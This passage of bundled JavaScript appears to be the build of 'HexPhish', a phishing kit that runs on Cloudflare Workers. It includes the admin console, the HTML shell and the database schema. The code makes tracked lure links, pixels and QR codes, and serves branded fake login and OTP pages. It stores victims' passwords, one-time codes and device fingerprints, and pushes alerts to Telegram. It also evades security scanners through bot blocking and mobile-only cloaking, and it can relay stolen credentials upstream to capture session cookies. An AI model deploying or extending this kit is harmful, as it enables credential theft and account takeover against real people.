    return origin + "/track/click?" + q;
  }
  function updateQuickGen() {
    var c = $("genCampaign").value.trim(), u = $("genTarget").value.trim();
    var link = publicBase() + "/track/click?c=" + encodeURIComponent(c) + "&u=" + encodeURIComponent(u);
    $("genLink").value = link;
    $("openLogin").href = "/login?c=" + encodeURIComponent(c) + "&u=" + encodeURIComponent(u);
    var box = $("qrBox");
    if (!box.hidden) { box.textContent = ""; var img = document.createElement("img"); img.alt = "QR code"; img.src = qrUrl(link); box.appendChild(img); box.appendChild(el("div", "hint", "Scan to open the tracked link.")); }
  }
  function updateLinks() {
    var c = $("lkCampaign").value.trim(), u = $("lkTarget").value.trim();
    var tool = $("lkTool").value, fmt = $("lkFormat").value;
    var link = buildWorkLink(c, u, tool, fmt);
    $("lkOut").value = link;
    $("lkPixel").value = '<img src="' + publicBase() + "/track/open.gif?c=" + encodeURIComponent(c) + "&u=" + encodeURIComponent(u) + '" width="1" height="1" alt="">';
    var previewCamp = c || "test";
    $("lkPreview").href = "/login?c=" + encodeURIComponent(previewCamp) + "&u=" + encodeURIComponent(u || "preview");
    var box = $("lkQr"); box.textContent = "";
    var img = document.createElement("img"); img.alt = "QR code"; img.src = qrUrl(link); box.appendChild(img);
    var info = el("div", "hint");
    info.innerHTML = "";
    info.appendChild(el("div", "", "Pretty link: " + campaignLink(c || "campaign", u || "target")));
    info.appendChild(el("div", "", "Logs opens, clicks, credentials, OTP and device fingerprints."));
    box.appendChild(info);
  }
  function setExportLinks() {
    var t = encodeURIComponent(token);
    $("exportCsv").href = "/api/export?format=csv&token=" + t;
    $("exportJson").href = "/api/export?format=json&token=" + t;
  }

  // ---------------------------------------------------------------- templates & settings
  function fillTemplates() {
    var s = state.settings;
    $("tplLanding").value = s.landing_html || "";
    $("tplLandingB").value = s.landing_b_html || "";
    $("tplPortal").value = s.portal_html || "";
    $("tplOtp").value = s.otp_html || "";
    $("setAb").checked = s.ab_test === "1";
  }
  function fillSettings() {
    var s = state.settings;
    $("setTitle").value = s.site_title || "";
    $("setPublicUrl").value = s.public_url || "";
    $("setDecoy").value = s.decoy_url || "";
    $("setRate").value = s.rate_limit_per_min || "0";
    $("setRetention").value = s.retention_days || "0";
    $("setTurnstileKey").value = s.turnstile_site_key || "";
    $("setTurnstileSecret").value = "";
    $("setTurnstileSecret").placeholder = s.turnstile_secret_set ? "•••••• (configured)" : "not configured";
    $("setBots").checked = s.block_bots === "1";
    $("setCloak").checked = s.cloak_mobile_only === "1";
    $("setOtpMode").checked = s.otp_mode === "1";
    $("setNotify").checked = s.notify_enabled !== "0";
    $("setOtpLabel").value = s.otp_label || "";
    $("setNotifyKinds").value = s.notify_kinds || "";
    $("setWebhook").value = s.webhook_url || "";
    $("setReportTitle").value = s.report_title || "";
    $("setReportNotes").value = s.report_notes || "";
    $("setRelay").value = s.relay_url || "";
    $("viewerToken").value = s.viewer_token_set ? "•••••••••••••••••••• (configured — rotate to reveal a new one)" : "";
    $("tgHelp").innerHTML = "<p>1. Create a bot with <b>@BotFather</b> and copy its token.</p>" +
      "<p>2. Set Worker secrets: <code>TELEGRAM_BOT_TOKEN</code>, <code>TELEGRAM_CHAT_ID</code> and optionally <code>TELEGRAM_WEBHOOK_SECRET</code>.</p>" +
      "<p>3. Point Telegram at <code>https://&lt;worker&gt;/telegram/webhook</code> (setWebhook with <code>secret_token</code>) — or run <code>python3 hexphish.py telegram --set-webhook</code>.</p>" +
      "<p>Bot commands: <code>/latest [n]</code>, <code>/stats</code>, <code>/campaigns</code>, <code>/export csv|json</code>, <code>/clear confirm</code>, <code>/purge</code>, <code>/help</code>. Alerts fire for kinds: <code>" + (state.settings.notify_kinds || "credential,otp") + "</code>.</p>" +
      "<p>Discord: paste a channel webhook URL above (or set <code>NOTIFY_WEBHOOK</code> secret). Google Sheets: deploy an Apps Script <code>doPost</code> web app and paste its URL. Anything else receives JSON.</p>";
    $("cloudStatus").innerHTML = "<p>Worker URL: <code>" + location.origin + "</code></p>" +
      (s.public_url ? "<p>Public URL for generated links: <code>" + escHtml(s.public_url) + "</code></p>" : "<p>Public URL: not set (generated links use the Worker URL — set a custom domain above to change them).</p>") +
      "<p>Role: <b>" + state.role + "</b>" + (state.settings.encryption_at_rest ? " · AES-256-GCM encryption at rest is <b>enabled</b> (DATA_KEY set)" : " · encryption at rest is off (set DATA_KEY secret to enable)") + "</p>" +
      "<p>Retention: " + (Number(state.settings.retention_days || 0) > 0 ? "events older than " + state.settings.retention_days + " days are purged (cron + manual)" : "keep forever") + " · rate limit: " + (Number(state.settings.rate_limit_per_min || 0) || "off") + "/min · A/B: " + (state.settings.ab_test === "1" ? "on" : "off") + "</p>" +
      "<p>Telegram env secrets are read from the Worker; alerts show up here only after you configure them.</p>";
  }
  async function saveTemplates() {
    if (!isAdmin()) return;
    try {
      await api("/api/settings", { method: "POST", body: {
        landing_html: $("tplLanding").value, landing_b_html: $("tplLandingB").value,
        portal_html: $("tplPortal").value, otp_html: $("tplOtp").value, ab_test: $("setAb").checked
      }});
      toast("Templates saved");
      await loadSettings();
    } catch (e) { toast("Save failed: " + e.message); }
  }
  async function saveSettings() {
    if (!isAdmin()) return;
    try {
      await api("/api/settings", { method: "POST", body: {
        site_title: $("setTitle").value, public_url: $("setPublicUrl").value.trim(), decoy_url: $("setDecoy").value,
        rate_limit_per_min: $("setRate").value, retention_days: $("setRetention").value,
        turnstile_site_key: $("setTurnstileKey").value, turnstile_secret: $("setTurnstileSecret").value,
        block_bots: $("setBots").checked, cloak_mobile_only: $("setCloak").checked,
        otp_mode: $("setOtpMode").checked, notify_enabled: $("setNotify").checked,
        otp_label: $("setOtpLabel").value, notify_kinds: $("setNotifyKinds").value,
        webhook_url: $("setWebhook").value, report_title: $("setReportTitle").value,
        report_notes: $("setReportNotes").value, relay_url: $("setRelay").value
      }});
      toast("Settings saved");
      await loadSettings();
    } catch (e) { toast("Save failed: " + e.message); }
  }

  // ---------------------------------------------------------------- data loading
  async function loadSettings() {
    var res = await api("/api/settings");
    var data = await res.json();
    state.settings = data.settings || {};
    state.role = data.role || "admin";
    applyRole(); fillSettings(); fillTemplates();
  }
  async function loadCampaigns() {
    var res = await api("/api/campaigns");
    var data = await res.json();
    state.campaigns = data.campaigns || [];
    renderCampaignSelects(); renderCampaigns();
  }
  async function loadAnalytics() {
    var res = await api("/api/analytics");
    state.analytics = await res.json();
    renderAnalytics();
  }
  async function load(manual) {
    try {
      var results = await Promise.all([api("/api/events?limit=500"), api("/api/campaigns"), api("/api/analytics")]);
      var evData = await results[0].json();
      var campData = await results[1].json();
      state.analytics = await results[2].json();
      var events = evData.events || [];
      state.events = events;
      state.stats = evData.stats || {};
      state.campaigns = campData.campaigns || [];
      var maxId = 0, fresh = [];
      events.forEach(function (e) {
        var id = Number(e.id || 0);
        if (id > maxId) maxId = id;
        if (id > state.lastMaxId && (e.kind === "credential" || e.kind === "otp" || e.kind === "click" || e.kind === "visit")) fresh.push(e);
      });
      if (!state.firstLoad && fresh.length && state.lastMaxId > 0) notifyNew(fresh);
      state.lastMaxId = Math.max(state.lastMaxId, maxId);
      state.firstLoad = false;
      try { localStorage.setItem("hx_last_events", JSON.stringify(events.slice(0, 60))); } catch (e) {}
      showApp();
      renderStats(); renderEvents(); renderCampaignSelects(); renderCampaigns(); renderAnalytics();
      $("updated").textContent = "HexPhish cloud · updated " + new Date().toLocaleTimeString() + (state.role === "viewer" ? " · read-only" : "");
      if (manual) toast("Refreshed");
    } catch (err) {
      if (String(err.message) !== "unauthorized") $("updated").textContent = "Load failed: " + err.message;
    }
  }
  async function refreshAll() {
    try { await loadSettings(); await Promise.all([load(), loadTargets()]); } catch (e) {}
  }
  function start() {
    setExportLinks();
    loadSettings().then(function () {
      load().then(function () { loadTargets(); });
    }).catch(function () { load(); });
    if (state.timer) clearInterval(state.timer);
    state.timer = setInterval(function () { if (!document.hidden && token) load(); }, 5000);
  }

  // ---------------------------------------------------------------- tabs
  function switchTab(name) {
    state.tab = name;
    var tabs = document.querySelectorAll("#tabs button");
    for (var i = 0; i < tabs.length; i++) tabs[i].classList.toggle("active", tabs[i].getAttribute("data-tab") === name);
    var sections = document.querySelectorAll("section.tab");
    for (var j = 0; j < sections.length; j++) sections[j].hidden = sections[j].id !== "tab-" + name;
    if (name === "links") updateLinks();
    if (name === "analytics") { loadAnalytics().catch(function () {}); renderAnalytics(); }
    if (name === "campaigns") loadTargets();
  }

  // ---------------------------------------------------------------- events wiring
  $("gateForm").addEventListener("submit", function (e) {
    e.preventDefault();
    token = $("tokenInput").value.trim();
    if (!token) return;
    sessionStorage.setItem("hx_admin_token", token);
    start();
  });
  $("refreshBtn").addEventListener("click", function () { load(true); });
  $("fKind").addEventListener("change", renderEvents);
  $("fSource").addEventListener("change", renderEvents);
  $("fCampaign").addEventListener("change", renderEvents);
  $("fSearch").addEventListener("input", renderEvents);
  $("genCampaign").addEventListener("input", updateQuickGen);
  $("genTarget").addEventListener("input", updateQuickGen);
  $("copyLink").addEventListener("click", function () { copyText($("genLink").value, "Link copied"); });
  $("qrToggle").addEventListener("click", function () { var box = $("qrBox"); box.hidden = !box.hidden; updateQuickGen(); });
  $("openLogin").addEventListener("click", function () { /* href updated in updateQuickGen */ });
  $("clearBtn").addEventListener("click", async function () {
    if (!isAdmin()) return;
    if (!confirm("Delete all captured events? This cannot be undone.")) return;
    try { await api("/api/clear", { method: "POST" }); toast("Log cleared"); state.lastMaxId = 0; load(); }
    catch (e) { toast("Clear failed: " + e.message); }
  });
  $("campaignForm").addEventListener("submit", saveCampaign);
  $("cfReset").addEventListener("click", resetCampaignForm);
  $("tgAdd").addEventListener("click", addTargets);
  $("tgRefresh").addEventListener("click", loadTargets);
  $("tgCampaign").addEventListener("change", function () { state.tgCampaign = $("tgCampaign").value; loadTargets(); });
  $("tgFile").addEventListener("change", function (e) {
    var file = e.target.files && e.target.files[0];
    if (!file) return;
    var reader = new FileReader();
    reader.onload = function () { $("tgBulk").value = String(reader.result || ""); toast("CSV loaded — click Add targets"); };
    reader.readAsText(file);
  });
  document.querySelectorAll("#tabs button").forEach(function (b) {
    b.addEventListener("click", function () { switchTab(b.getAttribute("data-tab")); });
  });
  $("printReport").addEventListener("click", function () { toast("Choose 'Save as PDF' in the print dialog"); setTimeout(function () { window.print(); }, 150); });
  $("lkCampaign").addEventListener("input", updateLinks);
  $("lkTarget").addEventListener("input", updateLinks);
  $("lkFormat").addEventListener("change", updateLinks);
  $("lkTool").addEventListener("change", updateLinks);
  $("lkCopy").addEventListener("click", function () { copyText($("lkOut").value, "Link copied"); });
  $("lkCopyPixel").addEventListener("click", function () { copyText($("lkPixel").value, "Pixel snippet copied"); });
  $("lkWhatsApp").addEventListener("click", function () {
    var link = $("lkOut").value;
    if (!link) return;
    window.open("https://wa.me/?text=" + encodeURIComponent("Please review this: " + link), "_blank", "noopener");
  });
  $("lkTelegram").addEventListener("click", function () {
    var link = $("lkOut").value;
    if (!link) return;
    window.open("https://t.me/share/url?url=" + encodeURIComponent(link) + "&text=" + encodeURIComponent("Please review this"), "_blank", "noopener");
  });
  $("lkNative").addEventListener("click", async function () {
    var link = $("lkOut").value;
    if (navigator.share) {
      try { await navigator.share({ title: "HexPhish link", text: "Please review this", url: link }); }
      catch (e) { /* cancelled */ }
    } else copyText(link, "Native share unavailable — link copied");
  });
  $("tplSave").addEventListener("click", saveTemplates);
  $("tplPreviewA").addEventListener("click", function () { window.open("/login?c=test&u=preview&v=a", "_blank", "noopener"); });
  $("tplPreviewB").addEventListener("click", function () { window.open("/login?c=test&u=preview&v=b", "_blank", "noopener"); });
  $("tplResetA").addEventListener("click", function () { $("tplLanding").value = ""; toast("Landing A cleared — click Save templates"); });
  $("tplResetB").addEventListener("click", function () { $("tplLandingB").value = ""; toast("Landing B cleared — click Save templates"); });
  $("setSave").addEventListener("click", saveSettings);
  $("setPurge").addEventListener("click", async function () {
    try { var res = await api("/api/purge", { method: "POST" }); var data = await res.json(); toast("Purged " + data.deleted + " expired event(s)"); load(); }
    catch (e) { toast("Purge failed: " + e.message); }
  });
  $("viewerRotate").addEventListener("click", async function () {
    if (!isAdmin()) return;
    if (!confirm("Rotate the viewer token? The old viewer token stops working immediately.")) return;
    try {
      var res = await api("/api/viewer-token", { method: "POST" });
      var data = await res.json();
      $("viewerToken").value = data.viewer_token;
      toast("Viewer token rotated — copy it now");
      loadSettings();
    } catch (e) { toast("Rotate failed: " + e.message); }
  });

  // ---- PWA: service worker + install prompt
  if ("serviceWorker" in navigator) {
    window.addEventListener("load", function () { navigator.serviceWorker.register("/sw.js").catch(function () {}); });
  }
  window.addEventListener("beforeinstallprompt", function (e) {
    e.preventDefault(); state.deferredInstall = e; $("installBtn").hidden = false;
  });
  $("installBtn").addEventListener("click", async function () {
    if (!state.deferredInstall) return;
    state.deferredInstall.prompt();
    try { await state.deferredInstall.userChoice; } catch (e) {}
    state.deferredInstall = null; $("installBtn").hidden = true;
  });
  document.addEventListener("visibilitychange", function () { if (!document.hidden && token) load(); });

  // ---- boot
  updateQuickGen();
  if (sharedText) {
    try { $("lkTarget").value = sharedText.slice(0, 200); } catch (e) {}
  }
  if (token) {
    if (sharedText) { switchTab("links"); updateLinks(); }
    start();
  } else {
    showGate();
  }
})();`;
  }
});

// lib/admin.js
var admin_exports = {};
__export(admin_exports, {
  ADMIN_CSS: () => ADMIN_CSS,
  ADMIN_JS: () => ADMIN_JS,
  SW_JS: () => SW_JS,
  adminShell: () => adminShell
});
function adminShell() {
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<meta name="theme-color" content="#0d1117">
<meta name="apple-mobile-web-app-capable" content="yes">
<meta name="apple-mobile-web-app-status-bar-style" content="black-translucent">
<title>Captures \u2014 HexPhish</title>
<link rel="manifest" href="/manifest.webmanifest">
<link rel="icon" href="/icon.svg" type="image/svg+xml">
<link rel="apple-touch-icon" href="/icon.svg">
<style>${APP_CSS}</style>
</head>
<body>
<header class="topbar">
  <div class="brandbox">
    <img src="/icon.svg" alt="" class="brandicon">
    <div>
      <h1>HexPhish <span class="ver">v2</span></h1>
      <div class="sub" id="updated">Cloud console \xB7 loading\u2026</div>
    </div>
  </div>
  <div class="topactions">
    <button id="installBtn" type="button" hidden>Install</button>
    <button id="refreshBtn" type="button">Refresh</button>
  </div>
</header>

<div id="gate" class="gate" hidden>
  <h2>Unlock console</h2>
  <p id="gateMsg">Enter your ADMIN_TOKEN (full access) or viewer token (read-only).</p>
  <form id="gateForm">
    <input id="tokenInput" type="password" placeholder="Admin or viewer token" autocomplete="off" required>
    <button class="primary" type="submit">Open dashboard</button>
  </form>
</div>

<main id="app" hidden>
  <nav class="tabs" id="tabs">
    <button type="button" data-tab="captures" class="active">Captures</button>
    <button type="button" data-tab="campaigns">Campaigns</button>
    <button type="button" data-tab="analytics">Analytics</button>
    <button type="button" data-tab="links">Links &amp; QR</button>
    <button type="button" data-tab="templates">Templates</button>
    <button type="button" data-tab="settings">Settings</button>
  </nav>

  <section class="tab" id="tab-captures">
    <div class="stats" id="statsRow"></div>
    <div class="toolbar">
      <select id="fKind">
        <option value="all">All events</option>
        <option value="credential">Credentials</option>
        <option value="otp">OTP</option>
        <option value="click">Clicks</option>
        <option value="open">Opens</option>
        <option value="visit">Visits</option>
        <option value="fp">Fingerprints</option>
      </select>
      <select id="fSource">
        <option value="all">All sources</option>
        <option value="worker">Worker</option>
        <option value="pyphisher">PyPhisher</option>
        <option value="other">Other</option>
      </select>
      <select id="fCampaign"><option value="all">All campaigns</option></select>
      <input id="fSearch" type="search" placeholder="Search user, password, OTP, IP, raw\u2026">
    </div>
    <div class="panel">
      <h3>Quick tracked link</h3>
      <div class="row">
        <input id="genCampaign" placeholder="Campaign" value="test">
        <input id="genTarget" placeholder="Target label / email" value="demo@example.com">
      </div>
      <div class="link-out">
        <input id="genLink" readonly>
        <button id="copyLink" type="button">Copy</button>
        <button id="qrToggle" type="button">QR</button>
      </div>
      <div id="qrBox" hidden></div>
    </div>
    <div class="panel">
      <h3>Actions</h3>
      <div class="row">
        <a class="btn" id="exportCsv" href="#">Export CSV</a>
        <a class="btn" id="exportJson" href="#">Export JSON</a>
        <a class="btn" id="openLogin" href="/login?c=test&u=preview" target="_blank" rel="noopener">Preview page</a>
        <button class="btn danger" id="clearBtn" type="button" data-admin-only>Clear log</button>
      </div>
    </div>
    <div class="events" id="events"></div>
    <div class="foot">Auto-refreshes every 5s \xB7 stored in Cloudflare D1 \xB7 classifier alerts via Telegram / webhook</div>
  </section>

  <section class="tab" id="tab-campaigns" hidden>
    <div class="panel">
      <h3>Create / edit campaign</h3>
      <form id="campaignForm" data-admin-only>
        <input type="hidden" id="cfEditing" value="">
        <div class="grid2">
          <div><label>Name</label><input id="cfName" placeholder="payroll-q1" required></div>
          <div><label>Description</label><input id="cfDescription" placeholder="HR payroll update"></div>
          <div><label>Redirect after submit (optional)</label><input id="cfRedirect" placeholder="https://real-site.example/"></div>
          <div><label>Expires at (optional)</label><input id="cfExpires" type="datetime-local"></div>
          <div><label>Max clicks (0 = unlimited)</label><input id="cfMaxClicks" type="number" min="0" value="0"></div>
          <div><label>Template</label>
            <select id="cfTemplate">
              <option value="">Default (site title)</option>
              <option value="oauth">OAuth consent style</option>
              <option value="custom">Custom HTML (Templates tab)</option>
            </select>
          </div>
          <div><label>Per-campaign ingest token</label><input id="cfIngest" readonly></div>
          <div class="checks">
            <label><input type="checkbox" id="cfOneTime"> One-time link (first submit disables)</label>
            <label><input type="checkbox" id="cfOtp"> Require OTP step</label>
            <label><input type="checkbox" id="cfActive" checked> Active</label>
          </div>
        </div>
        <div class="row" style="margin-top:10px">
          <button class="primary" type="submit" style="width:auto">Save campaign</button>
          <button type="button" id="cfReset">New / reset</button>
        </div>
      </form>
    </div>
    <div class="panel">
      <h3>Targets &amp; per-target links</h3>
      <div class="row" data-admin-only>
        <select id="tgCampaign" style="flex:1 1 140px"></select>
        <button type="button" id="tgRefresh">Load targets</button>
      </div>
      <div class="row" data-admin-only style="margin-top:8px">
        <textarea id="tgBulk" rows="3" placeholder="alice@example.com&#10;Bob Smith <bob@example.com>&#10;carol@example.com,Carol"></textarea>
      </div>
      <div class="row" data-admin-only>
        <input type="file" id="tgFile" accept=".csv,.txt" style="flex:1 1 180px">
        <button type="button" id="tgAdd">Add targets</button>
      </div>
      <div id="targetsList" class="targets"></div>
    </div>
    <div class="panel">
      <h3>Campaigns</h3>
      <div id="campaignList" class="campaigns"></div>
    </div>
  </section>

  <section class="tab" id="tab-analytics" hidden>
    <div class="report-head">
      <h2 id="reportTitle">HexPhish Engagement Report</h2>
      <div class="sub" id="reportMeta"></div>
    </div>
    <div class="panel">
      <h3>Funnel</h3>
      <div id="funnel" class="funnel"></div>
    </div>
    <div class="grid2">
      <div class="panel"><h3>Events by day</h3><div id="chartDay" class="chart"></div></div>
      <div class="panel"><h3>Top countries</h3><div id="chartCountry" class="chart"></div></div>
      <div class="panel"><h3>Browsers</h3><div id="chartBrowser" class="chart"></div></div>
      <div class="panel"><h3>Devices</h3><div id="chartDevice" class="chart"></div></div>
      <div class="panel"><h3>Operating systems</h3><div id="chartOs" class="chart"></div></div>
      <div class="panel"><h3>A/B variants</h3><div id="chartVariant" class="chart"></div></div>
    </div>
    <div class="panel">
      <h3>Campaign performance</h3>
      <div id="campaignPerf" class="table-wrap"></div>
    </div>
    <div class="row">
      <button type="button" id="printReport">Print / Save PDF</button>
    </div>
  </section>

  <section class="tab" id="tab-links" hidden>
    <div class="panel">
      <h3>Link &amp; QR builder</h3>
      <div class="grid2">
        <div><label>Campaign</label><input id="lkCampaign" list="lkCampaignList" placeholder="payroll-q1"></div>
        <div><label>Target label / email</label><input id="lkTarget" placeholder="alice@example.com"></div>
        <div><label>Format</label>
          <select id="lkFormat">
            <option value="pretty">Pretty URL (/c/campaign/target)</option>
            <option value="query">Query URL (/track/click?c=\u2026&amp;u=\u2026)</option>
          </select>
        </div>
        <div><label>Tool</label>
          <select id="lkTool">
            <option value="click">Click tracker (logs click \u2192 login)</option>
            <option value="login">Direct landing page</option>
            <option value="pixel">Tracking pixel</option>
          </select>
        </div>
      </div>
      <div class="link-out"><input id="lkOut" readonly><button id="lkCopy" type="button">Copy</button></div>
      <div class="link-out"><input id="lkPixel" readonly><button id="lkCopyPixel" type="button">Copy pixel</button></div>
      <div class="row" style="margin-top:10px">
        <button type="button" id="lkWhatsApp">Share on WhatsApp</button>
        <button type="button" id="lkTelegram">Share on Telegram</button>
        <button type="button" id="lkNative">Share\u2026</button>
        <a class="btn" id="lkPreview" href="/login?c=test&u=preview" target="_blank" rel="noopener">Open preview</a>
      </div>
      <div id="lkQr" class="qrbox"></div>
      <p class="hint">Pretty URLs only work for campaigns/targets that exist (or any target label for direct links). QR images are generated via api.qrserver.com; the link itself is yours.</p>
    </div>
  </section>

  <section class="tab" id="tab-templates" hidden>
    <div class="panel">
      <h3>Template editor</h3>
      <p class="hint">Leave blank to use the built-in pages. Placeholders: <code>{{campaign}}</code> <code>{{target}}</code> <code>{{variant}}</code> <code>{{site_title}}</code> <code>{{pixel_url}}</code> <code>{{turnstile}}</code>. Forms should POST to <code>/login</code> (or <code>/otp</code>) with hidden <code>campaign</code>, <code>target</code>, <code>variant</code> fields and inputs named <code>username</code> / <code>password</code> (or <code>otp</code>).</p>
      <div class="checks">
        <label><input type="checkbox" id="setAb"> A/B testing: split traffic between Landing A and Landing B</label>
      </div>
      <label>Landing page HTML (variant A / custom template)</label>
      <textarea id="tplLanding" rows="8" spellcheck="false" data-admin-only></textarea>
      <label>Landing page HTML (variant B, used when A/B is on)</label>
      <textarea id="tplLandingB" rows="8" spellcheck="false" data-admin-only></textarea>
      <label>Portal page HTML (after submit)</label>
      <textarea id="tplPortal" rows="6" spellcheck="false" data-admin-only></textarea>
      <label>OTP page HTML</label>
      <textarea id="tplOtp" rows="6" spellcheck="false" data-admin-only></textarea>
      <div class="row" style="margin-top:10px">
        <button class="primary" type="button" id="tplSave" style="width:auto" data-admin-only>Save templates</button>
        <button type="button" id="tplPreviewA">Preview A</button>
        <button type="button" id="tplPreviewB">Preview B</button>
        <button type="button" id="tplResetA">Clear A</button>
        <button type="button" id="tplResetB">Clear B</button>
      </div>
    </div>
  </section>

  <section class="tab" id="tab-settings" hidden>
    <div class="panel">
      <h3>General &amp; security</h3>
      <div class="grid2">
        <div><label>Site title (shown on landing pages)</label><input id="setTitle"></div>
        <div><label>Public URL (custom domain for generated links, optional)</label><input id="setPublicUrl" placeholder="https://secure.yourdomain.com"></div>
        <div><label>Decoy / safe redirect URL</label><input id="setDecoy" placeholder="https://example.com/"></div>
        <div><label>Rate limit per IP per minute (0 = off)</label><input id="setRate" type="number" min="0"></div>
        <div><label>Auto-purge events after N days (0 = keep forever)</label><input id="setRetention" type="number" min="0"></div>
        <div><label>Turnstile site key (optional)</label><input id="setTurnstileKey" placeholder="0x4AAA\u2026"></div>
        <div><label>Turnstile secret (blank = keep current)</label><input id="setTurnstileSecret" type="password" placeholder="\u2022\u2022\u2022\u2022\u2022\u2022"></div>
      </div>
      <div class="checks" style="margin-top:8px">
        <label><input type="checkbox" id="setBots"> Block known bots &amp; scanners</label>
        <label><input type="checkbox" id="setCloak"> Mobile-only cloaking (desktop \u2192 decoy)</label>
        <label><input type="checkbox" id="setOtpMode"> Require OTP step by default</label>
        <label><input type="checkbox" id="setNotify"> Send real-time alerts</label>
      </div>
      <div class="grid2" style="margin-top:8px">
        <div><label>OTP page label</label><input id="setOtpLabel"></div>
        <div><label>Alert kinds (comma separated)</label><input id="setNotifyKinds" placeholder="credential,otp"></div>
        <div><label>Webhook URL (Discord / Slack / Sheets / generic)</label><input id="setWebhook" placeholder="https://\u2026"></div>
        <div><label>Report title</label><input id="setReportTitle"></div>
        <div><label>Relay URL (optional \u2014 forward submitted credentials upstream &amp; capture session cookies)</label><input id="setRelay" placeholder="https://real-login.example/api/login"></div>
      </div>
      <label>Report notes (printed in the PDF report)</label>
      <textarea id="setReportNotes" rows="2"></textarea>
      <div class="row" style="margin-top:10px">
        <button class="primary" type="button" id="setSave" style="width:auto" data-admin-only>Save settings</button>
        <button type="button" id="setPurge">Purge expired now</button>
      </div>
    </div>
    <div class="panel">
      <h3>Read-only viewer token</h3>
      <p class="hint">A viewer token can open this dashboard and read/export events, but cannot change campaigns, templates, settings or clear data. Rotate it any time; the old token stops working immediately.</p>
      <div class="link-out"><input id="viewerToken" readonly placeholder="No viewer token set"><button type="button" id="viewerRotate" data-admin-only>Rotate token</button></div>
    </div>
    <div class="panel">
      <h3>Telegram bot &amp; alerts setup</h3>
      <div id="tgHelp" class="hint"></div>
    </div>
    <div class="panel">
      <h3>Cloud status</h3>
      <div id="cloudStatus" class="hint"></div>
    </div>
  </section>
</main>

<div class="toast" id="toast"></div>
<script src="/admin/assets/app.js"><\/script>
</body>
</html>`;
}
var ADMIN_JS, ADMIN_CSS, SW_JS;
var init_admin = __esm({
  "lib/admin.js"() {
    init_app_css();
    init_app_js();
    init_pages();
    ADMIN_JS = APP_JS;
    ADMIN_CSS = APP_CSS;
    SW_JS = SERVICE_WORKER;
  }
});

// worker.js
init_util();

// lib/db.js
init_util();
var DEFAULT_SETTINGS = {
  site_title: "Northwind Connect",
  block_bots: "0",
  cloak_mobile_only: "0",
  decoy_url: "",
  rate_limit_per_min: "0",
  retention_days: "0",
  otp_mode: "0",
  otp_label: "Verify your identity",
  notify_enabled: "1",
  notify_kinds: "credential,otp",
  turnstile_site_key: "",
  turnstile_secret: "",
  landing_html: "",
  landing_b_html: "",
  portal_html: "",
  otp_html: "",
  oauth_html: "",
  ab_test: "0",
  relay_url: "",
  webhook_url: "",
  viewer_token: "",
  report_title: "HexPhish Engagement Report",
  report_notes: "",
  public_url: ""
};
var SETTING_KEYS = Object.keys(DEFAULT_SETTINGS);
var SECRET_SETTINGS = /* @__PURE__ */ new Set(["turnstile_secret", "viewer_token"]);
var NEW_EVENT_COLUMNS = [
  ["otp", "TEXT NOT NULL DEFAULT ''"],
  ["variant", "TEXT NOT NULL DEFAULT ''"],
  ["fp", "TEXT NOT NULL DEFAULT ''"],
  ["meta", "TEXT NOT NULL DEFAULT ''"],
  ["encrypted", "INTEGER NOT NULL DEFAULT 0"]
];
var readyDbs = /* @__PURE__ */ new WeakSet();
async function ensureSchema(db) {
  if (readyDbs.has(db)) return;
  await db.batch([
    db.prepare(`
      CREATE TABLE IF NOT EXISTS events (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        created_at TEXT NOT NULL DEFAULT (strftime('%Y-%m-%dT%H:%M:%fZ', 'now')),
        kind TEXT NOT NULL,
        campaign TEXT NOT NULL DEFAULT '',
        target TEXT NOT NULL DEFAULT '',
        username TEXT NOT NULL DEFAULT '',
        password TEXT NOT NULL DEFAULT '',
        ip TEXT NOT NULL DEFAULT '',
        country TEXT NOT NULL DEFAULT '',
        city TEXT NOT NULL DEFAULT '',
        user_agent TEXT NOT NULL DEFAULT '',
        referer TEXT NOT NULL DEFAULT '',
        source TEXT NOT NULL DEFAULT '',
        raw TEXT NOT NULL DEFAULT '',
        otp TEXT NOT NULL DEFAULT '',
        variant TEXT NOT NULL DEFAULT '',
        fp TEXT NOT NULL DEFAULT '',
        meta TEXT NOT NULL DEFAULT '',
        encrypted INTEGER NOT NULL DEFAULT 0
      )
    `),
    db.prepare("CREATE INDEX IF NOT EXISTS idx_events_kind ON events(kind)"),
    db.prepare("CREATE INDEX IF NOT EXISTS idx_events_campaign ON events(campaign)"),
    db.prepare("CREATE INDEX IF NOT EXISTS idx_events_source ON events(source)"),
    db.prepare("CREATE INDEX IF NOT EXISTS idx_events_created ON events(created_at)"),
    db.prepare("CREATE INDEX IF NOT EXISTS idx_events_target ON events(target)"),
    db.prepare(`
      CREATE TABLE IF NOT EXISTS settings (
        key TEXT PRIMARY KEY,
        value TEXT NOT NULL DEFAULT ''
      )
    `),
    db.prepare(`
      CREATE TABLE IF NOT EXISTS campaigns (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        name TEXT NOT NULL UNIQUE,
        description TEXT NOT NULL DEFAULT '',
        redirect_url TEXT NOT NULL DEFAULT '',
        expires_at TEXT NOT NULL DEFAULT '',
        max_clicks INTEGER NOT NULL DEFAULT 0,
        one_time INTEGER NOT NULL DEFAULT 0,
        otp_mode INTEGER NOT NULL DEFAULT 0,
        template TEXT NOT NULL DEFAULT '',
        ingest_token TEXT NOT NULL DEFAULT '',
        active INTEGER NOT NULL DEFAULT 1,
        created_at TEXT NOT NULL DEFAULT (strftime('%Y-%m-%dT%H:%M:%fZ', 'now'))
      )
    `),
    db.prepare(`
      CREATE TABLE IF NOT EXISTS targets (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        campaign TEXT NOT NULL DEFAULT '',
        email TEXT NOT NULL DEFAULT '',
        name TEXT NOT NULL DEFAULT '',
        token TEXT NOT NULL UNIQUE,
        created_at TEXT NOT NULL DEFAULT (strftime('%Y-%m-%dT%H:%M:%fZ', 'now'))
      )
    `),
    db.prepare("CREATE INDEX IF NOT EXISTS idx_targets_campaign ON targets(campaign)"),
    db.prepare(`
      CREATE TABLE IF NOT EXISTS rate_limits (
        key TEXT PRIMARY KEY,
        window_start INTEGER NOT NULL DEFAULT 0,
        count INTEGER NOT NULL DEFAULT 0
      )
    `)
  ]);
  for (const [column, definition] of NEW_EVENT_COLUMNS) {
    try {
      await db.prepare(`ALTER TABLE events ADD COLUMN ${column} ${definition}`).run();
    } catch {
    }
  }
  readyDbs.add(db);
}
async function getSettings(env) {
  const rows = await env.DB.prepare("SELECT key, value FROM settings").all();
  const settings = { ...DEFAULT_SETTINGS };
